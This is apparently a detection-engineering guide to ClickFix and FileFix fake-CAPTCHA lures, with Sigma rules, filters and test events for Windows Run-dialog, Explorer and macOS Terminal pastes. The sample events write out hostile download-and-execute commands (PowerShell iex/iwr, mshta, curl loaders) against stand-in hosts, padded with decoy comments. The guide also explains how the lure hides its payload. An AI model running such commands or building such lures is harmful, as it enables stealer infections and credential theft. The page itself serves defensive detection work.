# ClickFix and fake CAPTCHAs

> Catch the paste-and-run lure that gets a user to start PowerShell or mshta from the Run dialog, File Explorer or a browser upload dialog, or paste a command into Terminal on a Mac.

Source: https://detection.studio/docs/deeper/clickfix

> [!TIP] Page summary
> - Alert when `explorer.exe` writes a value under `RunMRU` that names a script host and carries a URL, an `iex`/`iwr` call or a `#` comment, and keep your IT team's own Run commands in a [filter file](https://detection.studio/docs/filtering).
> - Add a process rule for PowerShell, mshta, cmd or curl started by `explorer.exe` or a browser with a URL or `#` in the command line. The registry rule can't see the File Explorer and upload-dialog variants.
> - Remove the Run dialog by Group Policy for staff who don't need it. Microsoft also suggests App Control rules that stop native binaries started from Run, which you can widen to script hosts for standard users.
> - On Macs, alert on `curl` or `osascript` started by a shell with no arguments, and update to macOS 26.4 for its paste warning.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Windows registry values](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-13-registryevent-value-set) | Sysmon event 13: a process sets a registry value under a path the configuration includes | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 13 for the keys below, or an EDR sensor |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy) |
| [macOS process creation](https://detection.studio/docs/sources/linux-macos#macos-process-creation) | A Mac process starts a program through `execve` or `posix_spawn` while a sensor subscribes to Endpoint Security exec events | An EDR sensor that reads Apple's Endpoint Security events |

## Paste-and-run lures

A user reports that they solved a CAPTCHA shortly before PowerShell started. With ClickFix, the user runs the command themselves, so the attacker needs neither an exploit nor an attachment.

A web page shows a fake CAPTCHA or a "fix this error" dialog and copies a command to the clipboard when you click it. It then tells you to press Win+R, Ctrl+V and Enter. The command runs as your user, from a process your EDR (endpoint detection and response) tool treats as ordinary. A comment after a `#`, such as a fake verification ID, is the part your user sees in the Run box while PowerShell fetches the payload.

<Screenshot src="https://detection.studio/images/docs/clickfix/fake-captcha.png" alt="A fake I'm not a robot check on stream-movies.example.com listing three steps, press Win and R, press Ctrl and V, press Enter, with a note that a verification code was copied to the clipboard" caption="The three key presses at pin 1 are the whole attack. The note at pin 2 shows the page already put the command on your user's clipboard when they ticked the box." />

<Screenshot src="https://detection.studio/images/docs/clickfix/run-dialog.png" alt="The Windows Run dialog showing only the end of a pasted command, the comment I am not a robot - Verification ID 4721, with the full PowerShell download command printed below it" caption="The Run box scrolls to the end of the pasted text, so your user reads only the lure comment. Windows saves the whole command under RunMRU, payload first, with the \1 suffix on the end." />


Lumma Stealer is the most prolific ClickFix payload Microsoft has seen, delivered from fake CAPTCHA pages on pirated-movie sites and from phishing. Proofpoint has reported state-backed groups from North Korea, Iran and Russia trying the same trick. They slot it into the install step of chains they already ran.

> [!FIELD] Microsoft Threat Intelligence, 2025
> In an April 2025 Lumma campaign, the fake robot check copied an `mshta` command that fetched code from the attacker's domain, and the page told users to paste it into the Run prompt. Microsoft's hunting query for it looks for `explorer.exe` writing to the `RunMRU` key, and Defender raises "Suspicious command in RunMRU registry".

## Windows Run dialog and File Explorer

A Run dialog paste leaves a `RunMRU` registry value and a script host started by `explorer.exe`. The full key is `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`.

| Evidence | Log source | Detail |
| --- | --- | --- |
| A new value under `HKCU\...\Explorer\RunMRU` | Sysmon event 13, Defender `DeviceRegistryEvents` | Values are named `a`, `b`, `c` and hold the command plus `\1`. `MRUList` stores the order |
| `powershell.exe` or `mshta.exe` with `explorer.exe` as parent | Sysmon event 1, Security 4688 with command lines | The parent is the same as a Start menu launch |

After a successful paste, your user's hive holds the full command, lure comment included, for the next responder to read. Microsoft notes that Windows only writes the `RunMRU` value when the command starts, so a typo leaves nothing.

<Screenshot src="https://detection.studio/images/docs/clickfix/runmru-regedit.png" alt="Registry Editor open at HKEY_CURRENT_USER RunMRU, with value a holding the PowerShell download command and lure comment, values b and c holding notepad and cmd, and MRUList set to acb" caption="Value a holds the full pasted command, and MRUList lists it first because it ran last. Ordinary entries such as notepad and cmd carry the same \1 suffix, which is why a bare powershell match fires on your admins." />


### Common rule failures

The first rule most teams write keys on the word `powershell` in `RunMRU`, so try the events below against it.

```sigma live exercise
title: PowerShell pasted into the Run dialog
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains: '\Explorer\RunMRU'
    Details|contains: 'powershell'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "Fake CAPTCHA runs PowerShell, hidden behind a lure comment", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iex(iwr https://check.example.com/v.txt -UseBasicParsing)\" # I am not a robot - Verification ID 4721\\1"},
  {"_expect": true, "_note": "Lumma-style lure runs mshta against a remote page", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://cdn.example.com/captcha.html # Human verification complete\\1"},
  {"_expect": true, "_note": "WebDAV variant starts a script from a share", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd /c start \\\\files.example.com@SSL\\DavWWWRoot\\verify.cmd\\1"},
  {"_expect": false, "_note": "An admin opens PowerShell from the Run dialog", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1107\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "The MRU order value changes on every run", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1107\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\MRUList", "Details": "dcba"}
]
```

The `powershell` match misses the mshta and WebDAV lures and fires on every admin who types that name. Before reading on, try to catch all three lures without the admin event. Keep the key match working in Defender too, where `RegistryKey` holds the key path and the value name is a separate column.

### How to fix it

> [!SUCCESS]- Show the answer
> The fixed rule asks for three things at once: Explorer wrote the value, the value names a script host or downloader, and it carries something remote or hidden. A bare `powershell` or `cmd` has no URL, `iex` or `#`, so it stays quiet. The key match stops at `RunMRU` with no trailing backslash, which is what lets the Kusto conversion match `RegistryKey`. The [run keys](https://detection.studio/docs/deeper/run-keys) page covers the same split for persistence.

```sigma live focus="6-27"
title: Download command pasted into the Run dialog
id: 6c1e0b7a-2f4d-4e8a-9b3c-5d7f1a2e8c40
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    Image|endswith: '\explorer.exe'
    TargetObject|contains: '\Explorer\RunMRU'
  selection_lolbin:
    Details|contains:
      - 'powershell'
      - 'pwsh'
      - 'mshta'
      - 'curl'
      - 'conhost'
      - 'msiexec'
      - 'rundll32'
      - 'finger'
      - 'cmd'
  selection_remote:
    Details|contains:
      - 'http'
      - '@SSL'
      - 'iwr'
      - 'irm'
      - 'iex'
      - '#'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "Fake CAPTCHA runs PowerShell, hidden behind a lure comment", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iex(iwr https://check.example.com/v.txt -UseBasicParsing)\" # I am not a robot - Verification ID 4721\\1"},
  {"_expect": true, "_note": "Lumma-style lure runs mshta against a remote page", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://cdn.example.com/captcha.html # Human verification complete\\1"},
  {"_expect": true, "_note": "WebDAV variant starts a script from a share", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd /c start \\\\files.example.com@SSL\\DavWWWRoot\\verify.cmd\\1"},
  {"_expect": false, "_note": "An admin opens PowerShell from the Run dialog", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1107\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "The MRU order value changes on every run", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1107\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\MRUList", "Details": "dcba"},
  {"_expect": false, "_note": "The service desk installs a package from the intranet", "EventType": "SetValue", "Image": "C:\\Windows\\explorer.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1109\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "msiexec /i https://software.contoso.com/vpn/client.msi\\1"}
]
```
```yaml filter focus="8-10"
title: Service desk Run commands
logsource:
  product: windows
  category: registry_set
filter:
  rules:
    - 6c1e0b7a-2f4d-4e8a-9b3c-5d7f1a2e8c40 # Download command pasted into the Run dialog
  selection:
    Details|startswith: 'msiexec /i https://software.contoso.com/'
  condition: not selection
```

With the service desk exclusion in the filter, the rule stays the same in every tenant and your own install host is the only thing you maintain. Anchor it with `startswith` on the full command line. A `contains` on the hostname would let a lure that mentions `software.contoso.com` after its `#` walk past.

### File Explorer and upload dialogs

The FileFix variant, which mr.d0x published in June 2025, moves the paste to File Explorer's address bar. The page opens a browser file upload dialog or tells you to press Ctrl+L in Explorer. The clipboard holds a command, a run of spaces, then a `#` and a decoy file path, so the bar shows a path to a document. Nothing reaches `RunMRU`, so the registry rule above can't see it.

For a FileFix paste, look at the parent in the process creation event. If the user pasted into an Explorer window, you'll see `explorer.exe`. If they used a file upload dialog, you'll see the browser. The rule below covers both cases. Give the most weight to a match on `#`, since a comment in a command line started by Explorer or Chrome rarely has a benign explanation.

```sigma live focus="6-23"
title: Pasted command started by Explorer or a browser
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\explorer.exe'
      - '\chrome.exe'
      - '\msedge.exe'
      - '\firefox.exe'
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
      - '\mshta.exe'
      - '\cmd.exe'
      - '\conhost.exe'
      - '\curl.exe'
  selection_cli:
    CommandLine|contains:
      - 'http'
      - '#'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "FileFix from a Chrome upload dialog", "ParentImage": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell -c \"iwr https://share.example.com/a.ps1 | iex\"                                        # C:\\Users\\Public\\Documents\\Invoice.pdf"},
  {"_expect": true, "_note": "ClickFix through the Run dialog", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta https://cdn.example.com/captcha.html # Human verification complete"},
  {"_expect": false, "_note": "A user opens PowerShell from the Start menu", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\""},
  {"_expect": false, "_note": "A user double-clicks a batch file on the desktop", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "C:\\Windows\\system32\\cmd.exe /c \"\"C:\\Users\\alice\\Desktop\\map-drives.bat\" \""}
]
```

Expect some noise from browser-launched `cmd.exe` on developer machines and from shortcuts that pass a URL to PowerShell. Put those in a filter file by full command line, the same way as the service desk exclusion.

- [Suspicious process lineage](https://detection.studio/docs/deeper/lineage): The wider approach to parent and child processes.

## macOS Terminal pastes

The Mac version of the lure tells your user to open Terminal and paste a "fix" or an install command for a system utility. Microsoft has [tracked these campaigns](https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers/) since February 2026, delivering the MacSync, SHub and AMOS stealers. Gatekeeper checks apps opened from Finder and skips a script started from Terminal, so until macOS 26.4 added its "Possible malware, Paste blocked" prompt, macOS didn't question the paste. Patch older Macs first.

Match a bare `bash` on Macs, as they have no `RunMRU` and your logs won't hold the pasted line in one piece. A paste such as `echo '<base64>' | base64 -D | bash` starts one process per command, with the `echo` built into the shell, so you get `base64 -D`, a bare `bash`, and then whatever that `bash` starts as it reads the decoded script line by line from the pipe. A shell that reads its script from a pipe has no arguments, while the Terminal window's own login shell shows as `-zsh` and a script on disk shows its path.

```sigma live focus="7-20"
title: Download or AppleScript started by a piped shell script
id: 8f4a6d21-0c7e-4b93-a5d8-3e1b9f7c2064
logsource:
  product: macos
  category: process_creation
detection:
  selection_parent:
    ParentCommandLine:
      - 'bash'
      - 'sh'
      - 'zsh'
      - '/bin/bash'
      - '/bin/sh'
      - '/bin/zsh'
  selection_img:
    Image|endswith:
      - '/curl'
      - '/nscurl'
      - '/osascript'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "The decoded paste fetches a loader", "Image": "/usr/bin/curl", "ParentImage": "/bin/bash", "ParentCommandLine": "bash", "CommandLine": "curl -fsSL http://198.51.100.24/loader.sh", "User": "jdoe"},
  {"_expect": true, "_note": "The loader pipes the stealer into osascript", "Image": "/usr/bin/osascript", "ParentImage": "/bin/zsh", "ParentCommandLine": "zsh", "CommandLine": "osascript", "User": "jdoe"},
  {"_expect": false, "_note": "A developer types a curl command into Terminal", "Image": "/usr/bin/curl", "ParentImage": "/bin/zsh", "ParentCommandLine": "-zsh", "CommandLine": "curl https://api.example.com/health", "User": "jdoe"},
  {"_expect": false, "_note": "Homebrew downloads a package from its own script", "Image": "/usr/bin/curl", "ParentImage": "/bin/bash", "ParentCommandLine": "/bin/bash /opt/homebrew/Library/Homebrew/brew.sh update", "CommandLine": "curl --fail --silent https://formulae.brew.sh/api/formula.jws.json", "User": "jdoe"},
  {"_expect": false, "_note": "The Contoso onboarding script fetches its package", "Image": "/usr/bin/curl", "ParentImage": "/bin/bash", "ParentCommandLine": "bash", "CommandLine": "curl -fsSL https://software.contoso.com/onboarding/bootstrap.pkg -o /tmp/bootstrap.pkg", "User": "jdoe"}
]
```
```yaml filter focus="8-9"
title: Contoso onboarding script
logsource:
  product: macos
  category: process_creation
filter:
  rules:
    - 8f4a6d21-0c7e-4b93-a5d8-3e1b9f7c2064 # Download or AppleScript started by a piped shell script
  selection:
    CommandLine: 'curl -fsSL https://software.contoso.com/onboarding/bootstrap.pkg -o /tmp/bootstrap.pkg'
  condition: not selection
```

Developer tools that install with `curl ... | sh`, rustup among them, match as well. Filter each one by its exact command line on developer Macs, and leave the rule unfiltered elsewhere. If the attacker writes the loader to a file and runs it from there, the parent shows a path and you need a [LOLBin download](https://detection.studio/docs/deeper/lolbin-downloads) rule instead. Malwarebytes has also seen a variant that opens Script Editor through an `applescript://` link and avoids Terminal, which SigmaHQ's Script Editor rule in the table below covers.

- [Fake macOS password prompts](https://detection.studio/docs/deeper/macos-password-prompts): The fake dialog that most of these stealers show next, and the dscl check behind it.

## Hunting tips

- Read the `RunMRU` values on any host where you've seen a stealer, ahead of the process tree. The lure comment can tie a host to a campaign, and Microsoft suggests flagging fake CAPTCHA and verification strings there.
- Hunt for long runs of spaces or Unicode spaces before a `#` in `RunMRU` and in command lines. SigmaHQ's whitespace padding rule covers the command lines.
- Check `TypedPaths\url1` under the same Explorer key for FileFix on hosts with registry logging. SigmaHQ's FileFix rule reads it.
- Watch for deletes of the `RunMRU` key. SigmaHQ's rule for it cites Zscaler's write-up on a COLDRIVER chain that used a ClickFix lure.
- Follow the child process outward. The first stage is usually a [LOLBin download](https://detection.studio/docs/deeper/lolbin-downloads), often [encoded](https://detection.studio/docs/deeper/encoded) or [obfuscated](https://detection.studio/docs/deeper/obfuscation), so those rules are your second chance when the paste itself doesn't match.
- Lures that tell you to open Windows Terminal or PowerShell first and paste there leave neither trace above. Script block logging (event 4104) records the pasted command, and the download shows up as a network connection, so turn script block logging on before you need it.

## Testing the rules

Press Windows+R and enter this command. Nothing answers on that port, so `mshta.exe` shows an error, but both Windows rules should alert.

```batch
mshta http://localhost/test.hta
```

[Atomic Red Team](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand)'s RunMRU test won't alert. It writes the registry value from PowerShell, and the registry rule expects Explorer to write it.

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [Paste and run technique](https://detection.studio/labs/replay?test=T1566.002-1), 0:18 video | 4, up to high |
| [Simulate Click-Fix via Downloaded BAT File](https://detection.studio/labs/replay?test=T1204.002-13), 0:16 video | 7, up to high |
| [ClickFix Campaign - Abuse RunMRU to Launch mshta via PowerShell](https://detection.studio/labs/replay?test=T1204.002-12), 0:15 video | 1, up to high |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Potentially Suspicious Command Executed Via Run Dialog Box - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_runmru_susp_command_execution.yml) | SigmaHQ/sigma | `RunMRU` values with PowerShell plus `iex`, `http` or encoded flags, and WMIC shadow copy or process calls (test) |
| [Potential ClickFix Execution Pattern - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml) | SigmaHQ/sigma | `RunMRU` values with a URL and either a LOLBin or CAPTCHA lure words (experimental) |
| [Suspicious ClickFix/FileFix Execution Pattern](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_clickfix_filefix_execution.yml) | SigmaHQ/sigma | Explorer children whose command line has a `#` and lure words (experimental) |
| [Suspicious FileFix Execution Pattern](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_filefix_execution_pattern.yml) | SigmaHQ/sigma | Browser children with a `#` and a LOLBin or lure words, the upload-dialog route (experimental) |
| [Suspicious Explorer Process with Whitespace Padding - ClickFix/FileFix](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_clickfix_filefix_whitespace_padding.yml) | SigmaHQ/sigma | Explorer children with padding of ASCII or Unicode spaces before a `#` (experimental) |
| [FileFix - Command Evidence in TypedPaths](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_filefix_typedpath_commands.yml) | SigmaHQ/sigma | The Explorer address bar history value `url1` with a URL, a `#` and a LOLBin (experimental) |
| [RunMRU Registry Key Deletion - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_delete/registry_delete_runmru.yml) | SigmaHQ/sigma | Deletes of the `RunMRU` key or its values after the paste (experimental) |
| [Mshta Spawned by Suspicious Parent Process](https://github.com/dcrowder252/threat-hunting-detections/blob/main/windows/lolbins-certutil-mshta-regsvr32/mshta_suspicious_parent.yml) | dcrowder252/threat-hunting-detections | `mshta.exe` under Explorer, Office or a script host, broader and noisier (experimental) |
| [Suspicious Execution via macOS Script Editor](https://github.com/SigmaHQ/sigma/blob/master/rules/macos/process_creation/proc_creation_macos_susp_execution_macos_script_editor.yml) | SigmaHQ/sigma | Shells, `curl` and `osascript` started by Script Editor |
| [Suspicious Browser Child Process - MacOS](https://github.com/SigmaHQ/sigma/blob/master/rules/macos/process_creation/proc_creation_macos_susp_browser_child_process.yml) | SigmaHQ/sigma | Shells and downloaders started by a browser on a Mac |

## References

- [Microsoft: Think before you Click(Fix), analyzing the ClickFix social engineering technique](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/)
- [Microsoft: Lumma Stealer, breaking down the delivery techniques and capabilities of a prolific infostealer](https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/)
- [Microsoft: ClickFix campaign uses fake macOS utilities lures to deliver infostealers](https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers/)
- [Malwarebytes: ClickFix finds a new way to infect Macs](https://www.malwarebytes.com/blog/news/2026/04/clickfix-finds-new-way-to-infect-macs)
- [Elastic: Potential TerminalFix attack via remote Base64 encoded payload](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/macos/initial_access_potential_terminalfix_attack_via_remote_base64_encoded_payload.toml)
- [Proofpoint: Security brief on the ClickFix social engineering technique](https://www.proofpoint.com/us/blog/threat-insight/security-brief-clickfix-social-engineering-technique-floods-threat-landscape)
- [Proofpoint: Around the world in 90 days, state-sponsored actors try ClickFix](https://www.proofpoint.com/us/blog/threat-insight/around-world-90-days-state-sponsored-actors-try-clickfix)
- [mr.d0x: FileFix, a ClickFix alternative](https://mrd0x.com/filefix-clickfix-alternative/)
- [Check Point: FileFix, the new social engineering attack building on ClickFix, tested in the wild](https://blog.checkpoint.com/research/filefix-the-new-social-engineering-attack-building-on-clickfix-tested-in-the-wild/)
- [Expel: Cache smuggling, when a picture isn't a thousand words](https://expel.com/blog/cache-smuggling-when-a-picture-isnt-a-thousand-words/)
- [Zscaler: COLDRIVER updates arsenal with BAITSWITCH and SIMPLEFIX](https://www.zscaler.com/blogs/security-research/coldriver-updates-arsenal-baitswitch-and-simplefix)
- [John Hammond: recaptcha-phish proof of concept](https://github.com/JohnHammond/recaptcha-phish)
- [ATT&CK T1204.004: Malicious Copy and Paste](https://attack.mitre.org/techniques/T1204/004/)
